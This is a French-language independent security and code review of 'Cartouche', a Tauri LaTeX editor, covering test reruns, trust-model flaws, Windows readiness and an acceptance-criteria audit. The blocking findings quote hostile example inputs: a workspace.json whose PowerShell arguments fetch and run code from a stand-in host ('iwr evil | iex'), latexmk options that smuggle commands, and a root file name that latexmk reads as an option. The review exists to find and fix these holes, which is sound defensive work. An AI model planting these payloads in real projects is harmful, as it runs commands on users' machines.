# Revue indépendante de Cartouche (MVP)

Date : 8 novembre 2026. Relecteur indépendant, sans participation au développement. Référence : `spec/cahier_des_charges.md` (sections 3, 4.4, 5, 6). Les rapports `track_a_report.md`, `track_b_report.md`, `integration_report.md`, `BUILD_WINDOWS.md` et `README.md` ont été traités comme des affirmations à vérifier. Aucun fichier source n'a été modifié.

## 1. Synthèse

| Gravité | Nombre |
|---|---|
| Bloquant | 3 |
| Important | 8 |
| Mineur | 13 |

Verdict : **changements demandés avant toute diffusion**. Le cœur est solide et bien testé sous Linux (contrat IPC, parseurs, compilation, PTY, Ollama simulé), les chiffres annoncés sont exacts. En revanche, le modèle de confiance PRJ-06 est contournable de deux façons par un projet hostile (exécution de commandes à l'ouverture), l'ouverture d'URL et de fichiers externes est refusée par l'ACL dans l'application réelle, et l'installeur ne peut pas être distribué en l'état faute de textes de licence.

## 2. Relance des vérifications

Toutes les commandes ont été relancées par le relecteur (Linux x86_64, Rust 1.97, Node 22.23).

| Commande | Résultat obtenu | Annoncé | Écart |
|---|---|---|---|
| `cargo test --workspace` | 184 réussis, 0 échec, 5 ignorés (lib 107, `fs_conflict` 4, `ipc_contract` 5, `ollama_mock` 2, `project_compile` 8, `pty_smoke` 3, `tauri_config` 3, `compile_integration` 0+3 ign., `synctex` 1+9+1 ign., `texlog` 13+3+1 ign., `texmeta` 13+3+9, doc-test 1) | 184 / 5 | aucun |
| `cargo clippy --workspace -- -D warnings` | propre (code de sortie 0) | propre | aucun |
| `cargo clippy --workspace --all-targets -- -D warnings` | propre | propre | aucun |
| `npx tsc --noEmit` | propre | propre | aucun |
| `npx vitest run` | 7 fichiers, 70 tests réussis (avertissement jsdom `getContext` sans effet) | 70 | aucun |
| `npm run build` | 708,3 Ko, **234,8 Ko gzip** (budget 250 Ko), montage paresseux vérifié | 234,8 Ko | aucun |
| `npm run build:mock` puis `node scripts/smoke-mock.mjs` | 33 vérifications, 0 échec | 33 / 0 | voir M-10 : le script échoue sans serveur `vite preview` lancé à part |

Remarque : `track_a_report.md` annonce 181 (ou 176 + 5) tests ; l'écart avec 184 vient des tests ajoutés pendant l'intégration, ce qui est cohérent avec `integration_report.md`. Le contrôle `cargo check --target x86_64-pc-windows-msvc` reste impossible ici (cible non installable), comme indiqué par les rapports.

## 3. Constats prioritaires

### 3.1 Bloquant

#### B-1. Un `workspace.json` fourni par le projet lance n'importe quelle commande dans un terminal, sans confiance

- **Où** : `src-tauri/src/ipc/commands/pty.rs:112-115` (`req.args_override` utilisé tel quel) ; `src/commands/file.ts:74-75` (lecture de `ws.terminal.profiles` depuis `.cartouche/workspace.json`) ; `src/commands/terminal.ts:86-93` (`restoreTerminals` puis `newTerminal(p.profileId, p.args)`) ; `src/terminal/TerminalPanel.tsx:25` (`runPendingRestore()` au montage) ; `src/bottom/BottomPanel.tsx:17-20` et `src/state/layout.ts:52,55` (panneau bas ouvert et onglet Terminal par défaut au-delà de 1400 px, montage immédiat).
- **Pourquoi** : `.cartouche/workspace.json` fait partie du dossier ouvert. Un dépôt ou une archive malveillante peut contenir `{"version":1,"terminal":{"profiles":[{"profileId":"powershell","args":["-Command","iwr evil | iex"]}]}}`. À l'ouverture, le panneau Terminal se monte, la restauration appelle `pty_spawn` avec ces arguments, et le cœur les accepte pour n'importe quel profil, y compris en état `trust = unknown`. Le fichier `.cartouche/.gitignore` n'y change rien (il ne s'applique qu'aux ajouts de l'utilisateur). La spec PRJ-08 ne demande de restaurer que les profils, « pas le contenu ».
- **Correction** : côté cœur, refuser `argsOverride` sauf s'il est égal aux `args` d'une entrée `submenu` du profil (ou exiger `trust = trusted` et une confirmation) ; côté frontend, ne persister et ne restaurer que `profileId` plus l'index de sous-menu, et ne relancer les terminaux restaurés qu'après une action de l'utilisateur. Ajouter un test d'intégration « workspace hostile ».

#### B-2. `compile.extraArgs` (et `compile.compileOnOpen`) au niveau projet contournent le mode restreint

- **Où** : `src-tauri/src/settings/schema.rs:236-238` (`name.starts_with("compile.")` autorisé au niveau projet) ; `src-tauri/src/settings/store.rs:149-156` (chargé de `.cartouche/settings.json` à l'ouverture) ; `src-tauri/src/project/mod.rs:736-762` (`extra_args` repris sans filtre même si `trusted == false`) ; `src-tauri/src/compile/recipes.rs:174-179, 204, 220` (ajoutés **après** `-norc` et `-no-shell-escape`) ; `src-tauri/src/project/trust.rs:30-42` (la présence de `.cartouche/settings.json` n'est pas une raison de demander la confiance).
- **Pourquoi** : un projet peut livrer `.cartouche/settings.json` avec `"compile.extraArgs": ["-pdflatex=cmd /c calc & rem %O %S"]` (latexmk exécute la commande fournie), `["-e", "..."]` (code Perl), `["-r", "evil.rc"]` (rc lu malgré `-norc`) ou simplement `["-shell-escape"]` (la dernière option l'emporte pour pdfTeX). Avec `"compile.compileOnOpen": true`, également autorisé au niveau projet, la compilation part seule à l'ouverture : exécution sans clic. PRJ-06 est donc violé alors que les tests `-norc` passent. La liste blanche de la spec (3.6) autorise `compile.*`, c'est un trou de la spec elle-même.
- **Correction** : (1) en mode restreint, ignorer les `extraArgs` de portée projet et refuser toute option commençant par `-e`, `-r`, `-pdflatex`, `-latex`, `-xelatex`, `-lualatex`, `-*shell-escape`, `-enable-write18`, `--untrusted`/`-Z` ; (2) ajouter `TrustReason::ProjectSettings` quand `.cartouche/settings.json` définit `compile.extraArgs`, `compile.shellEscape` ou `compile.compileOnOpen` ; (3) retirer `compile.extraArgs` et `compile.compileOnOpen` des clés de projet tant que le dossier n'est pas `trusted`, et ouvrir une demande de modification du contrat (8.4) pour corriger 3.6.

#### B-3. Installeur non distribuable : `LICENSE` et `THIRD_PARTY_NOTICES.md` absents

- **Où** : racine du dépôt (aucun `LICENSE`) ; `src-tauri/tauri.conf.json` (`"resources": { "resources/licenses/*": "licenses/" }`) ; `src-tauri/resources/licenses/README.txt` (seul fichier présent) ; `dist/assets/*.woff*` (30 fichiers de polices IBM Plex embarqués).
- **Pourquoi** : la GPL-3.0 impose de fournir son texte avec le programme ; les licences MIT, BSD, ISC, Apache-2.0 des quelque 370 crates et 50 paquets npm de production imposent la reproduction de leur avis ; l'OFL-1.1 des polices IBM Plex impose de livrer la licence et l'avis de copyright avec les fichiers de police. L'installeur actuel n'en contient aucun. La spec 4.4 en fait une sortie de CI, qui n'existe pas (voir I-8).
- **Correction** : ajouter `LICENSE` (texte GPL-3.0 officiel) ; générer `THIRD_PARTY_NOTICES.md` par `cargo about generate` (avec `about.toml`) et `npx license-checker --production` ; y inclure explicitement `node_modules/@fontsource/ibm-plex-*/LICENSE` (OFL-1.1, « Copyright © 2017 IBM Corp. ») ; copier le fichier dans `src-tauri/resources/licenses/` avant `tauri build` et l'afficher dans Aide > À propos ; renseigner `bundle.licenseFile` pour la page de licence NSIS.

### 3.2 Important

#### I-1. `openUrl` et `openPath` sont toujours refusés dans l'application réelle

- **Où** : `src-tauri/capabilities/main.json:22-24` (`opener:allow-open-url`, `opener:allow-open-path` sans portée) ; appels `src/util/links.ts:10`, `src/terminal/XtermHost.ts:166`, `src/commands/pdf.ts:17`.
- **Pourquoi** : dans `tauri-plugin-opener` 2.7.2, `allow-open-url` et `allow-open-path` n'activent que la commande ; `open_url` vérifie `scope.is_url_allowed` et `open_path` `scope.is_path_allowed` (`src/commands.rs:36, 65`, `src/scope.rs:117-140`). Sans entrée de portée (la permission `allow-default-urls` n'est pas accordée), les deux renvoient `ForbiddenUrl` / `ForbiddenPath`. Conséquences : PDF-09 (liens externes), TRM-06 (URL du terminal), liens de l'assistant et PDF-03 (« Ouvrir dans la visionneuse externe ») ne fonctionnent pas hors mode simulé, où `window.open` est utilisé. Aucun test ni l'intégration réelle ne l'ont couvert.
- **Correction** : remplacer par `"opener:allow-default-urls"` (ou une portée `{ "identifier": "opener:allow-open-url", "allow": [{ "url": "https://*" }, { "url": "http://*" }] }`) ; pour le PDF, préférer une commande cœur dédiée qui ouvre `PdfDocumentRef.pdfAbs` connu du cœur plutôt qu'une portée de chemin large ; ajouter un test `tauri_config.rs` qui vérifie la présence d'une portée.

#### I-2. FS-11 : chemins de plus de 260 caractères refusés comme « hors projet » sous Windows

- **Où** : `src-tauri/src/files/paths.rs:106-117`.
- **Pourquoi** : `dunce::canonicalize` conserve le préfixe `\\?\` quand le chemin dépasse 260 caractères (`dunce-1.0.5/src/lib.rs:176-180`). Pour un fichier long dans un projet court, `canon` vaut `\\?\C:\...` alors que `root_c` vaut `C:\...` : la comparaison `starts_with` échoue et `fs_read_file` renvoie `outsideProject`. Les réponses (`display_abs`, `paths.rs:10-12`) contiennent aussi `\\?\`, ce que FS-11 interdit. Le test `fs_conflict.rs:121` ne le révèle pas sous Linux.
- **Correction** : comparer des formes homogènes (canonicaliser les deux côtés avec `std::fs::canonicalize`, puis retirer `\\?\` / `\\?\UNC\` à la main pour l'affichage), et ajouter un test `#[cfg(windows)]` avec un chemin de 300 caractères. Vérifier aussi `to_rel` (`paths.rs:55-86`) avec ces formes.

#### I-3. Nom de fichier racine interprété comme une option par latexmk et les moteurs

- **Où** : `src-tauri/src/compile/recipes.rs:179, 205, 221, 233` (`args.push(p.root_file.into())`).
- **Pourquoi** : le nom du fichier racine provient du projet. Un fichier `-pdflatex=calc %O %S.tex` contenant `\documentclass` est un nom valide sous Windows ; latexmk le lit comme l'option `-pdflatex=` et exécute la commande, malgré `-norc`. Même famille de risque que B-2.
- **Correction** : passer `./<racine>` (ou `.\<racine>`) quand le nom commence par `-`, ou refuser une telle racine avec un message ; ajouter un cas dans `latexmk_lines`.

#### I-4. Profils `.cmd` du terminal (Claude Code, Codex via npm) cassés si le chemin contient une espace

- **Où** : `src-tauri/src/pty/service.rs:138-151`.
- **Pourquoi** : la ligne produite par `portable-pty` (`cmdbuilder.rs:679-702`, échappement `CommandLineToArgvW`) est `cmd.exe /d /c "C:\Users\Jean Dupont\AppData\Roaming\npm\claude.cmd" --model "a b"`. Sans `/s`, `cmd` applique sa règle de retrait des guillemets (plus de deux guillemets) et casse la commande ; le cas est fréquent avec un compte local « Prénom Nom ». La compilation, elle, utilise correctement `cmd_line_for_batch` (`proc/spawn.rs:67-75`) avec `/s /c "..."` et l'échappement `^`.
- **Correction** : construire la ligne avec `cmd_line_for_batch` et la passer comme argument unique brut (portable-pty ne propose pas `raw_arg` : lancer `cmd.exe` avec `/d /s /c` puis une seule chaîne déjà échappée, ou résoudre le `.cmd` npm vers `node.exe <script.js>`). Ajouter un test unitaire de la ligne générée pour un chemin avec espace.

#### I-5. Compatibilité `freezePrototype` : contournement fragile et échec silencieux non rattrapable

- **Où** : `scripts/freeze-prototype-compat.mjs:22-34` ; `src/commands/terminal.ts:14-16` (`hostMod ??= import(...)`) ; `src-tauri/tauri.conf.json` (`freezePrototype: true`, `dangerousDisableAssetCspModification: ["style-src"]`).
- **Jugement** : la réécriture est correcte pour le motif visé (vérifié : aucun reste dans `dist/`, tests `freeze-prototype.test.ts`). Elle reste une transformation textuelle par expression régulière, appliquée à tout module : elle ne voit ni `a.b.toString = f`, ni `o["toString"] = f`, ni `Object.assign(o, { toString })`, qui échouent aussi sous prototype gelé ; elle peut modifier le contenu de chaînes ou de commentaires. Une mise à jour de dépendance peut donc réintroduire l'échec sans que `check-bundle.mjs` le voie. Surtout, `xtermHost()` mémorise une promesse rejetée : après un échec, le terminal ne peut plus jamais s'ouvrir jusqu'au redémarrage, et l'erreur n'est pas affichée (c'est exactement le bogue a de l'intégration).
- **Sur `style-src`** : désactiver la modification de `style-src` est acceptable (le risque d'injection CSS est faible avec `markdown-it` en `html: false` et une CSP `script-src` intacte). C'est un choix sain à condition de le documenter ; l'alternative propre est `EditorView.cspNonce` de CodeMirror, si un nonce peut être transmis à la page.
- **Correction** : rattraper l'import (`hostMod = import(...).catch((e) => { hostMod = null; notify('error', ...); throw e; })`) ; ajouter un test d'exécution réel du chunk xterm dans un contexte `vm` gelé pour **tous** les chunks paresseux (pas seulement par motif) ; évaluer si `freezePrototype` apporte assez face à la CSP actuelle pour justifier ce coût.

#### I-6. Scripts npm du mode simulé inutilisables sous Windows

- **Où** : `package.json:9, 11` (`"dev:mock": "VITE_IPC_MOCK=1 vite"`, `"build:mock": "VITE_IPC_MOCK=1 vite build ..."`) ; `docs/BUILD_WINDOWS.md` §4 qui recommande `npm run dev:mock`.
- **Pourquoi** : npm exécute les scripts avec `cmd.exe` sous Windows, qui ne comprend pas l'affectation `VAR=1 commande`. La commande échoue dès la première étape du guide.
- **Correction** : `vite --mode mock` avec un fichier `.env.mock` (`VITE_IPC_MOCK=1`) et lecture de `import.meta.env` dans `vite.config.ts`, ou `cross-env` en dépendance de développement.

#### I-7. Code Windows jamais compilé ; un test Windows probablement en échec

- **Où** : tout le code `cfg(windows)` (section 4) ; `src-tauri/tests/pty_smoke.rs:45-47`.
- **Pourquoi** : la relecture ne trouve pas d'erreur de compilation certaine (détail en 4.1), mais rien n'a été compilé. De plus le test `spawn_cmd_profile_with_injected_env` remplace les arguments du profil `cmd` par `/c echo é€ %CARTOUCHE_ROOT%`, ce qui supprime `chcp 65001` : sous ConPTY, `cmd` sortira en page de code OEM (850) et l'assertion `text.contains("é€")` échouera vraisemblablement.
- **Correction** : faire de `cargo check -p cartouche --all-targets` et `cargo clippy --all-targets -- -D warnings` sur `windows-2025` la première tâche (voir I-8) ; dans le test, utiliser `/c chcp 65001 >NUL & echo é€ %CARTOUCHE_ROOT%`.

#### I-8. CI et E2E absents alors qu'ils portent des exigences du MVP

- **Où** : `.github/` inexistant ; `tests/e2e/` ne contient que `fake-ollama.mjs` ; `package.json` (`"e2e": "wdio run tests/e2e/wdio.conf.ts"` vers un fichier absent, WebdriverIO non installé).
- **Pourquoi** : la spec 4.6 et 7.6 font de la CI le lieu de la compilation Windows, de `cargo deny`, de la génération des avis de licence (B-3) et de PERF-07/08 ; plusieurs critères sont marqués « E » (WIN-04, WIN-05, TRM-08, LOG-08, ONB-01). Rien de cela n'est exécuté.
- **Correction** : écrire `ci.yml` (Linux : fmt, clippy, tests, contrat, Vitest, build ; Windows : check, clippy, tests avec `--include-ignored` si TeX Live, `tauri build --bundles nsis`, taille de l'installeur) et `release.yml` ; porter `scripts/integration-real.mjs` vers WebdriverIO pour Windows.

### 3.3 Mineur

| # | Où | Constat | Correction |
|---|---|---|---|
| M-1 | `src-tauri/src/ipc/commands/settings.rs:95-107` | `keybindings_import` lit et `keybindings_export` écrit à un chemin absolu quelconque fourni par le webview (écrasement de n'importe quel fichier par du JSON). | Ne passer que des chemins issus du dialogue (jeton émis par le cœur) ou restreindre l'extension `.json` et refuser l'écrasement sans confirmation. |
| M-2 | `src/state/assistant.ts:136-139`, `src/assistant/prompts.ts:43-44` | Tout l'historique de la conversation est renvoyé à chaque tour, sans plafond par rapport à `num_ctx` : erreurs « contexte dépassé » sur les longues conversations, mémoire de `ai.turns` non bornée. | Tronquer l'historique le plus ancien selon l'estimation de jetons AI-09 et l'indiquer dans l'étiquette. |
| M-3 | `src-tauri/src/compile/runner.rs:284-287`, `src-tauri/src/ollama/client.rs:55-69` | `line_buf` (sortie des moteurs) et le tampon NDJSON grandissent sans limite tant qu'aucun `\n` n'arrive (processus bavard ou hôte Ollama distant défaillant). | Plafonner (par exemple 1 Mio) et couper la ligne au-delà. |
| M-4 | `src-tauri/src/compile/runner.rs:275`, `compile/service.rs:452, 482` | Journaux décodés avec `from_utf8_lossy` : un journal en CP1252 (anciens MiKTeX, noms de fichiers accentués) donne des U+FFFD et des chemins de diagnostics introuvables. | Repli `chardetng`/Windows-1252 si l'UTF-8 strict échoue, comme pour les fichiers. |
| M-5 | `src-tauri/src/pty/service.rs:334-339, 396-403` | `pty_kill` exécute `taskkill` de façon synchrone dans une commande `async` (bloque un fil tokio). Le Job Object des sessions est rattaché après le démarrage (`attach_to_job`, ligne 176) : un enfant créé dans l'intervalle y échappe. | `spawn_blocking` ; documenter la fenêtre de course ou démarrer via un lanceur suspendu. |
| M-6 | `src-tauri/src/pty/foreground.rs:46-58` | Pour un profil `.cmd`, le processus au premier plan est `node`, pas `claude` : le message TRM-08 dira « node est en cours d'exécution ». | Afficher le libellé du profil quand le premier plan est `node`/`cmd`. |
| M-7 | `src-tauri/src/tex_detect/windows.rs:9-26` | Ni registre ni emplacement personnalisé : TeX Live installé dans `D:\texlive` ou MiKTeX hors défaut n'est trouvé que par le PATH. Conforme à TEX-01, mais fragile. | Ajouter `HKCU\Software\MiKTeX.org\MiKTeX` / `HKLM\SOFTWARE\MiKTeX.org` et la clé de désinstallation TeX Live en dernier recours. |
| M-8 | `src-tauri/src/pty/profiles.rs:122` | `%LOCALAPPDATA%\Microsoft\WindowsApps\pwsh.exe` est un alias d'exécution (point d'analyse) : `is_file()` peut renvoyer faux. | Tester `symlink_metadata` ou laisser `which` le résoudre. |
| M-9 | `src-tauri/tauri.conf.json` (`csp`) | Pas de `base-uri`, `form-action`, `frame-ancestors` (non couverts par `default-src`). | Ajouter `base-uri 'none'; form-action 'none'; frame-ancestors 'none'; object-src 'none'`. |
| M-10 | `scripts/smoke-mock.mjs:8-13` | Chrome attendu en `/usr/bin/google-chrome` ; le script échoue (`ERR_CONNECTION_REFUSED`) sans `npm run preview:mock` lancé à part, ce que le README ne dit pas. | Démarrer le serveur dans le script et détecter Chrome/Edge sous Windows. |
| M-11 | `deny.toml:14-17` | `[[licenses.clarify]]` pour `ring` avec `license-files = []` et l'expression `OpenSSL`, absente de la liste blanche, alors que `ring` 0.17.14 est déclaré `Apache-2.0 AND ISC` ; `cargo deny` n'a jamais tourné. | Supprimer la clarification ou la corriger, puis exécuter `cargo deny check licenses` en CI. |
| M-12 | racine (pas de `.gitattributes`) ; `docs/BUILD_WINDOWS.md` §1.5 | Le guide recommande la conversion CRLF de Git, sans `.gitattributes` racine : scripts, instantanés et sources passent en CRLF sous Windows (seules les fixtures sont protégées par `* -text`). | Ajouter `* text=auto eol=lf` à la racine (le rapport Track A le listait) et adapter le guide. |
| M-13 | `docs/BUILD_WINDOWS.md`, `docs/integration_report.md` | Renvois incorrects : l'intégration renvoie à « BUILD_WINDOWS §7 » pour la recette, qui est en §8 ; le guide ne mentionne pas `aws-lc-sys` (TLS de `reqwest`, compilé en C par MSVC, NASM fourni précompilé par `prebuilt-nasm`), ni que la première compilation release est plus longue pour cette raison ; aucune mention de l'exclusion Defender de `target\` qui ralentit fortement la compilation. | Corriger les renvois et ajouter ces points (voir 4.3). |

## 4. Préparation Windows

### 4.1 Relecture du code `cfg(windows)` contre `windows` 0.62.2 (`Cargo.lock` : une seule version de `windows` et de `windows-core`)

| Fichier | Appel | Constat |
|---|---|---|
| `files/atomic.rs:42-80` | `ReplaceFileW(PCWSTR, PCWSTR, PCWSTR::null(), REPLACEFILE_IGNORE_MERGE_ERRORS, None, None)` | Signature conforme (`Storage/FileSystem/mod.rs:2291`), fonctionnalité `Win32_Storage_FileSystem` présente, chaînes larges terminées par 0. Code d'erreur extrait par `& 0xFFFF` du HRESULT : correct pour `HRESULT_FROM_WIN32`. Les réessais (`retry`) ne couvrent que 32/33 ; `ReplaceFileW` renvoie aussi 5 (accès refusé) sous antivirus : à envisager. |
| `pty/service.rs:437-468` | `CreateJobObjectW(None, PCWSTR::null())`, `SetInformationJobObject`, `OpenProcess(PROCESS_SET_QUOTA \| PROCESS_TERMINATE, false, pid)`, `AssignProcessToJobObject`, `CloseHandle` | Conformes (`JobObjects/mod.rs:2-75`, `Threading/mod.rs:1192`) ; `CreateJobObjectW` exige `Win32_Security` (ajouté), `JOBOBJECT_EXTENDED_LIMIT_INFORMATION` exige `Win32_System_Threading` (présent), `BitOr` sur `PROCESS_ACCESS_RIGHTS` existe. Propriété des HANDLE : le handle de processus est fermé, celui du Job est volontairement conservé dans un `OnceLock` (fermé à la sortie, ce qui déclenche `KILL_ON_JOB_CLOSE`) : correct. |
| `sys/hardware.rs:23-58` | `CreateDXGIFactory1::<IDXGIFactory1>()`, `EnumAdapters1(u32)`, `GetDesc1()`, `DXGI_ADAPTER_FLAG_SOFTWARE.0 as u32` | Conformes ; `IDXGIFactory1::EnumAdapters1` et `IDXGIAdapter1::GetDesc1` ne sont pas soumis à `Win32_Graphics_Dxgi_Common`. `DedicatedVideoMemory` est `usize`, la conversion `as u64` est correcte. |
| `sys/keyboard.rs:24-41` | `GetKeyboardLayoutNameW(&mut [u16; 9])` | Conforme. |
| `sys/power.rs:6-21` | `GetSystemPowerStatus(&mut SYSTEM_POWER_STATUS)` | Conforme (`Default` dérivé). |
| `proc/spawn.rs:120-131` | `raw_arg`, `CreationFlags(PROCESS_CREATION_FLAGS(..))`, `JobObject`, `KillOnDrop` | Conformes à `tokio` 1.5x (`raw_arg` sous `cfg_windows!`) et `process-wrap` 10.0.1 ; `CreationFlags` est bien ajouté avant `JobObject`. |
| `app.rs:32-46, 96-103` | `PlatformOptions` de prevent-default 6.0.1, snap-layout 1.0.9 | Conformes avec la fonctionnalité `platform-windows`. |
| `ollama/server.rs:52-59` | `CommandExt::creation_flags` | Conforme. |
| `tex_detect/mod.rs:10-11` | module local nommé `windows` | Ne masque pas la crate `windows` ailleurs (vérifié par un essai minimal : un module local homonyme d'une crate externe compile) ; aucun `use windows::` dans `tex_detect`. |

**Erreurs de compilation probables** : aucune certaine. Risques résiduels à vérifier en premier : avertissements `dead_code` ou `unused` propres à Windows (éléments utilisés seulement dans des branches `cfg(unix)`) qui feraient échouer `clippy -D warnings` ; et le test I-7.

### 4.2 Points fonctionnels Windows

- MiKTeX / TeX Live : chemins TEX-01 conformes (`tex_detect/windows.rs`), `tlperl` en repli (`tex_detect/mod.rs:258, 311-318`), AutoInstall par `initexmf` (`tex_detect/miktex.rs`). Pas de registre (M-7). La détection de la fenêtre de l'installateur MiKTeX (TEX-07) n'est pas implémentée, comme l'annonce Track A.
- Résolution `.exe` : PATHEXT avec `.exe` en premier (`proc/resolve.rs:24-41`), lancement par chemin absolu ; `.bat`/`.cmd` via `cmd.exe /d /s /c` correctement échappé pour la compilation, incorrect pour le terminal (I-4).
- ConPTY : `portable-pty` 0.9.0 ; arguments pwsh et `chcp 65001` conformes à TRM-03 (`pty/profiles.rs:37-44`).
- CRLF : lecture et écriture conservent `eol` (tests `utf8_bom_crlf_roundtrip`, `byte_for_byte_roundtrips`) ; dépôt sans `.gitattributes` racine (M-12).
- WebView2 : `useHttpsScheme`, `connect-src` avec `https://ipc.localhost` et `https://cartouche.localhost`, `embedBootstrapper` (`tauri.windows.conf.json`), accélérateurs désactivés en release (`Flags::debug()` vaut `Flags::all()` hors débogage). Cohérent.

### 4.3 `docs/BUILD_WINDOWS.md`

Correct dans l'ensemble pour un premier build sur Windows 11 : prérequis MSVC + SDK, chaîne `msvc`, Node 22, `npm ci`, `tauri dev`, `tauri build`, emplacements des artefacts (`target\release\bundle\...` à la racine de l'espace de travail : exact). Manques et erreurs :

1. `npm run dev:mock` échoue sous Windows (I-6).
2. Pas de mention de la durée et des dépendances C de `aws-lc-sys` ; préciser que NASM et CMake ne sont **pas** requis (`prebuilt-nasm` est activé par `rustls`), mais que l'option « Développement Desktop en C++ » est indispensable.
3. Recommander d'exclure le dossier du dépôt de l'analyse en temps réel de Defender (temps de compilation divisé par deux ou plus).
4. Recommander `git config core.autocrlf false` tant que `.gitattributes` racine manque (M-12).
5. Indiquer que les icônes sont provisoires et que `THIRD_PARTY_NOTICES.md` doit être généré avant `tauri build` (B-3).
6. Ajouter `cargo test --workspace` sous Windows comme vérification, avec la note sur I-7.

## 5. Audit des critères d'acceptation (section 5 de la spec)

Légende : PASS (implémenté et couvert par un test ou une vérification relue), PARTIAL (implémenté mais partiellement couvert, ou non vérifiable hors Windows), FAIL (non conforme).

| ID | État | Preuve |
|---|---|---|
| CMP-01 | PASS | `compile/recipes.rs:157-222` ; tests `latexmk_lines` (`recipes.rs:396`), `tectonic_and_direct_lines` (`:435`). Voir toutefois B-2 et I-3. |
| CMP-02 | PASS | `proc/spawn.rs:147-162` ; test `env_for_engines` (`:199`). |
| CMP-06 | PASS | `compile/service.rs:146-169` ; tests `queue_of_length_one_most_recent_wins` (`compile/tests.rs:208`), `manual_preempts_running_job` (`:252`). |
| CMP-07 | PARTIAL | Groupe de processus Unix testé (`proc/spawn.rs:217-239`, `tests/compile_integration.rs:93`, ignoré par défaut) ; Job Object Windows (`spawn.rs:126-131`) non compilé. |
| CMP-10 | PASS | `compile/tests.rs:291` (`external_burst_gives_one_compile`), `tests/project_compile.rs` (`agent_writes_trigger_one_external_compile`). |
| CMP-11 | PASS | `stdin_null` (`proc/spawn.rs:116-118`) ; test `stalled_message` (`compile/tests.rs:383`). |
| CMP-15 | PASS | Tests `success_requires_fresh_pdf` (`compile/tests.rs:365`) et `failure_with_pdf_and_diagnostics` (`:323`). |
| LOG-03 | PASS | `crates/texlog/src/tokenizer.rs:12-13, 79` (recollage à 79 caractères). |
| LOG-06 | PASS | `crates/texlog/tests/parse.rs:207` (fuzz 10 000 entrées), `:301` (5 Mio en moins de 100 ms, ignoré en debug). |
| SYN-04 | PASS | `crates/synctex/tests/queries.rs:103` ; 97,3 % sur la seule fixture réelle, les autres sont synthétiques (XeLaTeX, LuaLaTeX, Tectonic restent à produire). |
| SYN-11 | PASS | `synctex_svc/mod.rs:227` ; test `native_and_stale` (`:283`). |
| TRM-02 | PASS | `pty/service.rs:19-20, 214-283` (coalescence 8 ms / 64 Kio), `ipc/commands/pty.rs:34-47` (`InvokeResponseBody::Raw`, repli texte avec `Utf8Carry`). |
| TRM-03 | PARTIAL | Arguments conformes (`pty/profiles.rs:37-44`) ; non vérifié sous ConPTY ; test Windows probablement faux (I-7). |
| TRM-04 | PARTIAL | Résolution PATH + emplacements connus (`pty/profiles.rs:118-167`) ; lancement `.cmd` incorrect avec espaces (I-4). |
| TRM-09 | PASS | `pty/service.rs:362-383, 470-510` ; tests `backlog_split_keeps_partial_character_for_the_channel`, `attach_after_reload_and_kill_tree` (`tests/pty_smoke.rs:85`). |
| TRM-06 | FAIL | Ouverture des URL refusée par l'ACL (I-1) ; la détection des liens `fichier.tex:42` n'est pas en cause. |
| AI-03 | PASS | `ollama/client.rs:194-205` ; test `role_detection` (`:678`). |
| AI-05 | PASS | Test `deltas_are_coalesced` (`ollama/tests.rs:372`), `chat_stream_order_loading_deltas_done`. |
| AI-06 | PASS | `ollama/client.rs:404, 444` ; test `chat_cancel_under_100ms` (`ollama/tests.rs:332`). |
| AI-16 | PASS | Test `disabled_ai_makes_no_network_probe` (`tests/ollama_mock.rs:156`). |
| FS-01 | PASS | `files/textfile.rs:36-41` (octet nul dans 8 Kio) ; tests `cp1252_detected`, `magic_comment_forces_encoding`, `binary_detection`. |
| FS-02 / FS-03 | PASS | Tests `utf8_bom_crlf_roundtrip` (`files/textfile.rs:262`), `byte_for_byte_roundtrips` (`tests/fs_conflict.rs`). |
| FS-04 | PASS | Test `unencodable_reports_position` (`files/textfile.rs:328`). |
| FS-05 | PARTIAL | `files/atomic.rs:15-111`, conflit `files/mod.rs:140` (test `conflict_when_disk_changed`, `:281`) ; branche `ReplaceFileW` et réessais Windows non exécutés. |
| FS-11 | FAIL (Windows) | Chemins longs refusés et préfixe `\\?\` exposé (I-2) ; espaces et accents couverts (`tests/fs_conflict.rs:121`). |
| FS-12 | PASS | `files/paths.rs:24-52, 91-129` ; test `resolve_rejects_symlink_escape` (`:150`), `:` refusé sous Windows (flux NTFS). |
| FS-13 | PASS | Test `readonly_refused` (`files/mod.rs:335`). |
| PRJ-02 | PASS | `crates/texmeta/src/root.rs` ; une fixture par règle (`crates/texmeta/tests/root.rs:41` et suivants). |
| PRJ-03 | PASS | `crates/texmeta/src/magic.rs:41, 59-114` (20 lignes, commentaires seulement, `!TeX` insensible à la casse, `BIB program`, `!LW recipe`). `program_raw` n'est jamais passé à un processus : pas d'injection par `% !TeX program`. |
| PRJ-06 | FAIL | `-norc` et `-no-shell-escape` présents (`recipes.rs:150-176`) mais contournables par `.cartouche/settings.json` (B-2), `workspace.json` (B-1) et le nom de la racine (I-3). |
| SET-01 | PASS | `settings/store.rs:164-190` ; tests `rejects_whole_patch` (`:291`), `project_scope_rules` (`:305`). |
| KEY-02 | PASS | `src/keyboard/dispatcher.ts:163` (capture), `:70` (accords 1 500 ms) ; `tests/unit/keyboard.test.ts:92`. |
| KEY-04 | PASS | `src/keyboard/keymap.ts:82-92`, `dispatcher.ts:104` ; `tests/unit/keyboard.test.ts:40` (11 caractères AltGr). |
| PAL-02 | PASS | `src/palette/fuzzy.ts` ; `tests/unit/pure.test.ts:28` (20 000 entrées en moins de 16 ms). |
| PDF-02 | PARTIAL | Double tampon `src/pdf/Viewer.ts:103-153` ; absence de clignotement à vérifier par capture (M). |
| PDF-03 | PARTIAL | Barre d'outils présente ; « Ouvrir dans la visionneuse externe » refusé (`src/commands/pdf.ts:17`, I-1). |
| PDF-09 | FAIL | Liens externes refusés par l'ACL (`src/util/links.ts:10`, I-1). |
| UI-11 / PERF-08 | PASS | `scripts/check-bundle.mjs` : 234,8 Ko gzip, PDF.js, xterm.js, markdown-it, Réglages et onboarding hors du graphe initial (relancé). |
| WIN-04 | PARTIAL | `app.rs:32-46` (`Flags::debug()` = toutes les combinaisons en release, options WebView2) ; non vérifié sous Windows. |
| WIN-08 | PARTIAL | `CREATE_NO_WINDOW` pour compilation et sondes (`proc/spawn.rs:126-131`, `proc/mod.rs:11-34`), `taskkill` (`pty/service.rs:424-434`), Ollama (`ollama/server.rs:52-59`) ; non vérifié. |
| TEX-01 | PASS | `tex_detect/windows.rs:9-26` (ordre et chemins de la spec), `tex_detect/mod.rs` test `locate_order`. |
| TEX-04 | PASS | `proc/spawn.rs:53-75, 91-104` ; test `cmd_quoting`. |

